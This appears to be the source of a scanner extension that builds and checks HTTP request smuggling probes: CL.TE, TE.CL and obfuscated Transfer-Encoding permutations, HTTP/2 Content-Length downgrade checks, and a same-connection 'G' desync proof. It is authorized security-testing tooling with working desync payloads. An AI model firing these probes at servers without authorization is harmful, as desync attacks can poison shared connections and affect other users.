// Vexor active HTTP request smuggling extension.
// The Rust runner owns network I/O; this file builds probes and validates outcomes.

function utf8Size(value) {
  let size = 0;
  for (let index = 0; index < value.length; index++) {
    const code = value.charCodeAt(index);
    if (code < 0x80) size += 1;
    else if (code < 0x800) size += 2;
    else if (code >= 0xd800 && code <= 0xdbff && index + 1 < value.length) {
      size += 4;
      index++;
    } else size += 3;
  }
  return size;
}

function parseTemplate(raw) {
  const separator = raw.includes('\r\n\r\n') ? '\r\n\r\n' : '\n\n';
  const split = raw.indexOf(separator);
  const head = split >= 0 ? raw.slice(0, split) : raw;
  const originalBody = split >= 0 ? raw.slice(split + separator.length) : '';
  const lines = head.replace(/\r\n/g, '\n').split('\n');
  const first = lines.shift() || 'POST / HTTP/1.1';
  const parts = first.split(/\s+/);
  return {
    method: parts[0] || 'POST',
    path: parts[1] || '/',
    headers: lines.filter(line => {
      const name = line.split(':', 1)[0].trim().toLowerCase();
      return name && !['content-length', 'transfer-encoding', 'connection', 'proxy-connection'].includes(name);
    }),
    originalBody
  };
}

function permuteTE(name) {
  const header = 'Transfer-Encoding: chunked';
  switch (name) {
    case 'vanilla': return header;
    case 'underjoin1': return header.replace('-', '_');
    case 'spacejoin1': return header.replace('-', ' ');
    case 'space1': return header.replace(':', ' :');
    case 'nameprefix1': return 'Foo: bar\r\n ' + header;
    case 'nameprefix2': return 'Foo: bar\r\n\t' + header;
    case 'valueprefix1': return header + ' ';
    case 'nospace1': return header.replace(' ', '');
    case 'linewrapped1': return header.replace(' ', '\n ');
    case 'doublewrapped': return header.replace(' ', '\r\n \r\n ');
    case 'gareth1': return header.replace(':', '\n :');
    case 'badsetupCR': return 'Foo: bar\r' + header;
    case 'badsetupLF': return 'Foo: bar\n' + header;
    case 'vertwrap': return header + '\n\u000b';
    case 'tabwrap': return header + '\r\n\t';
    case 'multiCase': return 'tRANSFER-eNCODING: CHUNKED';
    case 'UPPERCASE': return header.toUpperCase();
    case '0dwrap': return 'Foo: bar\r\n\r' + header;
    case '0dspam': return header.slice(0, 3) + '\r' + header.slice(3);
    case 'connection': return 'Connection: Transfer-Encoding\r\n' + header;
    case 'spjunk': return header.replace(':', ' x:');
    case 'backslash': return header.replace('-', '\\');
    case '0dsuffix': return header + '\r';
    case 'tabsuffix': return header + '\t';
    default: throw new Error('Unknown TE permutation: ' + name);
  }
}

function request(template, config, permutation, lengthOffset, malformedClose, suffix) {
  const originalBody = template.originalBody || 'x=y';
  const ending = malformedClose ? '1\r\nZ\r\nQ\r\n\r\n' : '0\r\n\r\n';
  const chunkedBody = utf8Size(originalBody).toString(16) + '\r\n' + originalBody + '\r\n' + ending;
  const body = chunkedBody + (suffix || '');
  // Content-Length describes the pre-suffix chunk body plus the configured offset.
  // This intentionally leaves the suffix for the back-end parser in desync probes.
  const contentLength = Math.max(0, utf8Size(chunkedBody) + lengthOffset);
  const method = config.convert_get_to_post ? 'POST' : template.method;
  const lines = [method + ' ' + template.path + ' HTTP/1.1'].concat(template.headers);
  lines.push(permuteTE(permutation));
  lines.push('Content-Length: ' + contentLength);
  lines.push('Connection: close');
  return lines.join('\r\n') + '\r\n\r\n' + body;
}

function plainRequest(template, config) {
  const body = template.originalBody || 'x=y';
  const method = config.convert_get_to_post ? 'POST' : template.method;
  const lines = [method + ' ' + template.path + ' HTTP/1.1'].concat(template.headers);
  lines.push('Content-Length: ' + utf8Size(body));
  lines.push('Connection: keep-alive');
  return lines.join('\r\n') + '\r\n\r\n' + body;
}

function hostRequest(template, config, host) {
  const body = template.originalBody || 'x=y';
  const method = config.convert_get_to_post ? 'POST' : template.method;
  const headers = template.headers.filter(line => !/^host\s*:/i.test(line));
  const lines = [method + ' ' + template.path + ' HTTP/1.1', 'Host: ' + host].concat(headers);
  lines.push('Content-Length: ' + utf8Size(body));
  lines.push('Connection: keep-alive');
  return lines.join('\r\n') + '\r\n\r\n' + body;
}

function probeAction(id, label, raw, config) {
  return {
    id,
    label,
    mode: 'single',
    request: raw,
    options: {
      timeout_ms: config.timeout_ms,
      http2: false,
      normalize_line_endings: false,
      update_content_length: false,
      max_response_bytes: 1048576
    }
  };
}

function pipelineAction(id, label, requests, config) {
  return {
    id,
    label,
    mode: 'pipeline',
    requests,
    options: {
      timeout_ms: config.timeout_ms,
      http2: false,
      normalize_line_endings: false,
      update_content_length: false,
      max_response_bytes: 1048576
    }
  };
}

function h2Request(template, config, inconsistentLength) {
  const body = template.originalBody || 'x=y';
  const method = config.convert_get_to_post ? 'POST' : template.method;
  const lines = [method + ' ' + template.path + ' HTTP/1.1'].concat(
    template.headers.filter(line => !/^(content-length|transfer-encoding|connection)\s*:/i.test(line))
  );
  lines.push('Content-Length: ' + (inconsistentLength ? '1' : utf8Size(body)));
  return lines.join('\r\n') + '\r\n\r\n' + body;
}

function h2Action(id, label, raw, config) {
  return {
    id,
    label,
    mode: 'single',
    request: raw,
    options: {
      timeout_ms: config.timeout_ms,
      http2: true,
      normalize_line_endings: true,
      update_content_length: false,
      max_response_bytes: 1048576
    }
  };
}

function exchange(result) {
    return result && result.exchanges && result.exchanges[0];
}

function responded(result) {
  const item = exchange(result);
  return Boolean(item && item.response && !item.timed_out);
}

function timedOut(result) {
  const item = exchange(result);
  return Boolean(item && item.timed_out);
}

function summarize(result) {
  const item = exchange(result) || {};
  return {
    id: result.action_id,
    timedOut: Boolean(item.timed_out),
    status: item.response ? item.response.status : null,
    error: item.error || null,
    elapsedMs: item.elapsed_ms || result.elapsed_ms,
    flowIds: (result.flow_ids || []),
    responses: (result.exchanges || []).map(entry => ({
      status: entry.response ? entry.response.status : null,
      timedOut: Boolean(entry.timed_out),
      error: entry.error || null,
      body: entry.response ? String(entry.response.body || '').slice(0, 512) : '',
      flowId: entry.flow_id || null
    }))
  };
}

function buildPlan(config) {
  const selected = new Set(config.techniques || []);
  const permutations = config.permutations || ['vanilla'];
  const plan = [];
  for (const permutation of permutations) {
    const families = [];
    if (permutation === 'vanilla') {
      if (selected.has('CL.TE')) families.push('CL.TE');
      if (selected.has('TE.CL')) families.push('TE.CL');
    } else if (selected.has('TE.TE')) {
      families.push('CL.TE', 'TE.CL');
    }
    for (const family of families) plan.push({ family, permutation });
  }
  if (config.connection_checks) plan.push({ family: 'CONNECTION', permutation: 'host-state' });
  if (config.h2_checks) plan.push({ family: 'H2.CL', permutation: 'http2-downgrade' });
  return plan;
}

function familyActions(state, phase, round) {
  const current = state.plan[state.index];
  const prefix = 'f' + state.index + '-' + phase + (round === undefined ? '' : '-' + round) + '-';
  const template = state.template;
  const config = state.config;
  const permutation = current.permutation;
  if (current.family === 'H2.CL') {
    const round = state.h2 ? state.h2.round : 0;
    const roundPrefix = prefix + 'round' + round + '-';
    return [
      h2Action(
        roundPrefix + 'control',
        'HTTP/2 synchronized control',
        h2Request(template, config, false),
        config
      ),
      h2Action(
        roundPrefix + 'candidate',
        'HTTP/2 inconsistent Content-Length',
        h2Request(template, config, true),
        config
      )
    ];
  }
  if (current.family === 'CONNECTION') {
    const round = state.connection ? state.connection.round : 0;
    const roundPrefix = prefix + 'round' + round + '-';
    const plain = plainRequest(template, config);
    return [
      pipelineAction(
        roundPrefix + 'control',
        'Connection-state synchronized control',
        [plain, plain],
        config
      ),
      pipelineAction(
        roundPrefix + 'attack',
        'Connection-state Host contamination',
        [hostRequest(template, config, 'vexor-connection-state.invalid'), plain],
        config
      ),
      probeAction(roundPrefix + 'direct', 'Connection-state direct baseline', plain, config)
    ];
  }
  const make = (step, offset, malformed, suffix) => probeAction(
    prefix + step,
    current.family + ' / ' + permutation + ' / ' + phase + ' / ' + step,
    request(template, config, permutation, offset, malformed, suffix || ''),
    config
  );
  if (phase === 'confirm') {
    return [
      make('candidate', current.family === 'CL.TE' ? -6 : 1, current.family === 'CL.TE', current.family === 'TE.CL' ? 'X' : ''),
      make('control', 0, false, '')
    ];
  }
  if (current.family === 'CL.TE') {
    return [make('control', 0, false, ''), make('break', 0, true, ''), make('candidate', -6, true, '')];
  }
  return [make('control', 0, false, ''), make('candidate', 1, false, 'X')];
}

function beginFamily(state, index) {
  state.index = index;
  if (index >= state.plan.length) return withTabs({ state, actions: [] }, state);
  state.phase = 'probe';
  const current = state.plan[index];
  if (current.family === 'CONNECTION') {
    state.connection = { round: 0, results: [] };
  }
  if (current.family === 'H2.CL') {
    state.h2 = { round: 0, results: [] };
  }
  return withTabs({
    state,
    actions: familyActions(state, 'probe'),
    logs: [{ level: 'info', message: 'Testing ' + current.family + ' with ' + current.permutation }]
  }, state);
}

function familyFlowIds(state) {
  const prefix = 'f' + state.index + '-';
  const ids = new Set(state.baselineFlowIds || []);
  for (const [id, observation] of Object.entries(state.observations || {})) {
    if (id.startsWith(prefix)) for (const flow of observation.flowIds || []) ids.add(flow);
  }
  return Array.from(ids);
}

function matrixTab(state) {
  const rows = (state.matrix || []).map(row => [
    row.family,
    row.permutation,
    row.timing,
    row.pipeline,
    { text: row.verdict, level: row.level || 'info' }
  ]);
  return {
    id: 'smuggler-matrix',
    title: 'Smuggler matrix',
    blocks: [
      {
        type: 'key_values',
        items: [
          { key: 'Planned families', value: String(state.plan ? state.plan.length : 0) },
          { key: 'Completed', value: String((state.matrix || []).length) },
          { key: 'Operation', value: state.operation || 'differential' }
        ]
      },
      {
        type: 'table',
        columns: ['Family', 'Permutation', 'Timing', 'Pipeline', 'Verdict'],
        rows: rows.length ? rows : [['queued', '-', '-', '-', 'waiting']]
      }
    ]
  };
}

function withTabs(step, state) {
  step.tabs = [matrixTab(state)];
  return step;
}

function findingFor(state, pipelineConfirmed) {
  const current = state.plan[state.index];
  if (current.family === 'H2.CL') {
    return {
      severity: 'medium',
      title: 'HTTP/2 Content-Length parser differential (H2.CL lead)',
      summary: 'An HTTP/2 request with an inconsistent Content-Length produced a repeatable response differential against the synchronized HTTP/2 control. This is an H2.CL downgrade lead, not by itself proof of queue poisoning.',
      steps_to_reproduce: 'Open the linked HTTP/2 control and candidate. Compare the response status/body across the configured confirmation rounds. To prove exploitable H2 downgrade behavior, test an isolated environment where the HTTP/2 front-end forwards the request to an HTTP/1.1 back-end and inspect subsequent request boundaries.',
      impact: 'Some HTTP/2-to-HTTP/1.1 gateways mishandle Content-Length, which can create request-smuggling opportunities or front-end/back-end parser disagreements. Manual downgrade validation is required.',
      flow_ids: familyFlowIds(state)
    };
  }
  if (current.family === 'CONNECTION') {
    return {
      severity: 'high',
      title: 'HTTP connection-state contamination',
      summary: 'A same-connection Host-state probe reproducibly changed the response to the following request, while the synchronized control and direct baseline agreed. This indicates that connection-scoped parser state can influence a later request.',
      steps_to_reproduce: 'Open the linked control, Host-contaminated pipeline and direct baseline. Replay the pipeline in order on one connection and compare the second response. Repeat on a fresh connection to confirm consistency. Use only on authorized systems because stateful desynchronization can affect shared connections.',
      impact: 'Connection-scoped state or parser contamination can bypass host-based routing controls, poison later responses, or make a request inherit security context from another request.',
      flow_ids: familyFlowIds(state)
    };
  }
  const confirmations = state.confirm.results.filter(item => item.vulnerable).length;
  const evidence = pipelineConfirmed
    ? 'A same-connection pipeline changed the response to the following request only after the desync prefix, confirming that the leftover bytes were parsed as a new request.'
    : 'The desynchronization probe timed out while synchronized and malformed controls returned responses across repeated rounds.';
  return {
    severity: 'high',
    title: 'HTTP request smuggling: ' + current.family + ' (' + current.permutation + ')',
    summary: 'Active differential testing found a repeatable parser discrepancy. ' + evidence + ' Technique: ' + current.family + '; Transfer-Encoding permutation: ' + current.permutation + '; confirmed timing rounds: ' + confirmations + '.',
    steps_to_reproduce: 'Open the linked control, candidate and pipeline evidence. Replay the candidate with byte-exact Content-Length and Transfer-Encoding preserved. Compare the second response on the same connection against the synchronized pipeline control. Confirm only in an environment you are authorized to test; desynchronization probes can affect other users of a shared connection.',
    impact: 'Front-end and back-end servers appear to disagree about request boundaries. This can permit request queue poisoning, bypass of front-end controls, response confusion and attacks against other users depending on the deployment.',
    flow_ids: familyFlowIds(state)
  };
}

function finishFamily(state, vulnerable, pipelineStatus) {
  const current = state.plan[state.index];
  const timing = current.family === 'CONNECTION' || current.family === 'H2.CL'
    ? 'n/a'
    : state.confirm && state.confirm.results.every(item => item.vulnerable) ? 'confirmed' : 'clear';
  state.matrix = state.matrix || [];
  state.matrix.push({
    family: current.family,
    permutation: current.permutation,
    timing,
    pipeline: pipelineStatus || (state.config.pipeline_confirm ? 'pending' : 'off'),
    verdict: vulnerable ? 'VULNERABLE' : 'not confirmed',
    level: vulnerable ? 'error' : 'info'
  });
  const finding = vulnerable ? findingFor(state, pipelineStatus === 'confirmed') : null;
  const step = vulnerable && state.config.stop_on_finding ? { state, actions: [] } : beginFamily(state, state.index + 1);
  if (finding) step.findings = [finding];
  return withTabs(step, state);
}

globalThis.VexorExtension = {
  start({ context }) {
    const config = context.config;
    config.timeout_ms = Math.max(500, Math.min(30000, Number(config.timeout_ms) || 4000));
    config.confirmations = Math.max(1, Math.min(5, Math.floor(Number(config.confirmations) || 2)));
    config.techniques = Array.isArray(config.techniques) ? config.techniques : [];
    config.permutations = Array.isArray(config.permutations) && config.permutations.length ? config.permutations : ['vanilla'];
    config.pipeline_confirm = Boolean(config.pipeline_confirm);
    config.connection_checks = Boolean(config.connection_checks);
    config.h2_checks = Boolean(config.h2_checks);
    const template = parseTemplate(context.raw_request);
    const state = {
      phase: 'baseline',
      config,
      template,
      plan: [],
      index: -1,
      observations: {},
      baselineFlowIds: [],
      matrix: [],
      operation: context.operation || 'default'
    };
    return withTabs({
      state,
      actions: [probeAction('baseline', 'Synchronized baseline', request(template, config, 'vanilla', 0, false, ''), config)],
      logs: [{ level: 'warn', message: 'Active desynchronization testing started. Use only on authorized targets; shared connections may be affected.' }]
    }, state);
  },

  onResult({ state, result }) {
    state.observations = state.observations || {};
    state.observations[result.action_id] = summarize(result);
    const observation = state.observations[result.action_id];

    if (state.phase === 'baseline') {
      state.baselineFlowIds = observation.flowIds || [];
      if (!responded(result)) {
        return { state, actions: [], logs: [{ level: 'error', message: 'Baseline did not return a response; probes aborted to avoid unreliable timeout conclusions.' }] };
      }
      state.plan = buildPlan(state.config);
      if (!state.plan.length) return { state, actions: [], logs: [{ level: 'warn', message: 'No techniques selected.' }] };
      return beginFamily(state, 0);
    }

    if (state.phase === 'probe') {
      const current = state.plan[state.index];
      if (current.family === 'H2.CL') {
        if (!result.action_id.endsWith('-candidate')) return { state, actions: [] };
        const round = state.h2.round;
        const roundPrefix = 'f' + state.index + '-probe-round' + round + '-';
        const control = state.observations[roundPrefix + 'control'] || {};
        const candidate = state.observations[roundPrefix + 'candidate'] || {};
        const controlItem = (control.responses || [])[0];
        const candidateItem = (candidate.responses || [])[0];
        const differential = Boolean(
          controlItem && candidateItem &&
          controlItem.status !== null && candidateItem.status !== null &&
          controlItem.status >= 200 && controlItem.status < 300 &&
          (controlItem.status !== candidateItem.status || controlItem.body !== candidateItem.body)
        );
        state.h2.results.push(differential);
        if (differential && round + 1 < state.config.confirmations) {
          state.h2.round++;
          return withTabs({
            state,
            actions: familyActions(state, 'probe'),
            logs: [{ level: 'warn', message: 'HTTP/2 differential matched; repeating round ' + (round + 2) + '.' }]
          }, state);
        }
        const confirmed = state.h2.results.length === state.config.confirmations &&
          state.h2.results.every(Boolean);
        return finishFamily(state, confirmed, confirmed ? 'h2 differential' : 'not confirmed');
      }
      if (current.family === 'CONNECTION') {
        if (!result.action_id.endsWith('-direct')) return { state, actions: [] };
        const round = state.connection.round;
        const prefix = 'f' + state.index + '-probe-round' + round + '-';
        const control = state.observations[prefix + 'control'] || {};
        const attack = state.observations[prefix + 'attack'] || {};
        const direct = state.observations[prefix + 'direct'] || {};
        const controlSecond = (control.responses || [])[1];
        const attackSecond = (attack.responses || [])[1];
        const directSecond = (direct.responses || [])[0];
        const controlMatchesDirect = Boolean(
          controlSecond && directSecond &&
          controlSecond.status === directSecond.status &&
          controlSecond.body === directSecond.body
        );
        const contaminated = Boolean(
          controlMatchesDirect && attackSecond &&
          (attackSecond.status !== directSecond.status || attackSecond.body !== directSecond.body)
        );
        state.connection.results.push(contaminated);
        if (contaminated && round + 1 < state.config.confirmations) {
          state.connection.round++;
          return withTabs({
            state,
            actions: familyActions(state, 'probe'),
            logs: [{ level: 'warn', message: 'Connection-state differential matched; repeating round ' + (round + 2) + '.' }]
          }, state);
        }
        const confirmed = state.connection.results.length === state.config.confirmations &&
          state.connection.results.every(Boolean);
        return finishFamily(state, confirmed, confirmed ? 'confirmed' : 'not confirmed');
      }
      if (!result.action_id.endsWith('-candidate')) return { state, actions: [] };
      const control = state.observations['f' + state.index + '-probe-control'];
      const breakControl = state.observations['f' + state.index + '-probe-break'];
      const controlOk = control && !control.timedOut && control.status !== null;
      const breakOk = current.family === 'TE.CL' || (breakControl && !breakControl.timedOut && breakControl.status !== null);
      const vulnerable = observation.timedOut && controlOk && breakOk;
      if (!vulnerable) {
        return finishFamily(state, false);
      }
      state.confirm = { round: 0, expected: state.config.confirmations, results: [] };
      state.phase = 'confirm';
      return { state, actions: familyActions(state, 'confirm', 0) };
    }

    if (state.phase === 'confirm') {
      if (result.action_id.endsWith('-candidate')) return { state, actions: [] };
      const round = state.confirm.round;
      const candidate = state.observations['f' + state.index + '-confirm-' + round + '-candidate'];
      const control = state.observations['f' + state.index + '-confirm-' + round + '-control'];
      const vulnerable = Boolean(candidate && candidate.timedOut && control && !control.timedOut && control.status !== null);
      state.confirm.results.push({ round: round + 1, vulnerable, candidate, control });
      if (round + 1 < state.confirm.expected) {
        state.confirm.round++;
        return { state, actions: familyActions(state, 'confirm', state.confirm.round) };
      }
      const confirmed = state.confirm.results.every(item => item.vulnerable);
      if (!confirmed) return finishFamily(state, false, 'not confirmed');
      const current = state.plan[state.index];
      if (state.config.pipeline_confirm && current.family === 'CL.TE') {
        state.phase = 'poc';
        const prefix = 'f' + state.index + '-poc-';
        return withTabs({
          state,
          actions: [
            pipelineAction(
              prefix + 'attack',
              'Same-connection G desync proof',
              [
                request(state.template, state.config, current.permutation, 1, false, 'G')
                  .replace('Connection: close', 'Connection: keep-alive'),
                plainRequest(state.template, state.config)
              ],
              state.config
            ),
            pipelineAction(
              prefix + 'control',
              'Same-connection synchronized control',
              [plainRequest(state.template, state.config), plainRequest(state.template, state.config)],
              state.config
            )
          ],
          logs: [{ level: 'warn', message: 'Timing desync matched; confirming with a same-connection pipeline.' }]
        }, state);
      }
      return finishFamily(state, true, state.config.pipeline_confirm ? 'unsupported' : 'off');
    }

    if (state.phase === 'poc') {
      if (result.action_id.endsWith('-poc-attack')) return { state, actions: [] };
      const prefix = 'f' + state.index + '-poc-';
      const attack = state.observations[prefix + 'attack'] || {};
      const control = state.observations[prefix + 'control'] || {};
      const attackSecond = (attack.responses || [])[1];
      const controlSecond = (control.responses || [])[1];
      const signatureChange = Boolean(
        attackSecond &&
        controlSecond &&
        !attackSecond.timedOut &&
        !controlSecond.timedOut &&
        (attackSecond.status !== controlSecond.status ||
          /GPOST|unrecognized method|invalid method/i.test(attackSecond.body || ''))
      );
      const confirmed = Boolean(
        (attack.responses || []).length >= 2 &&
        (control.responses || []).length >= 2 &&
        controlSecond &&
        controlSecond.status !== null &&
        signatureChange
      );
      if (!confirmed) {
        return finishFamily(state, false, 'not confirmed');
      }
      return finishFamily(state, true, 'confirmed');
    }

    return { state, actions: [] };
  }
};
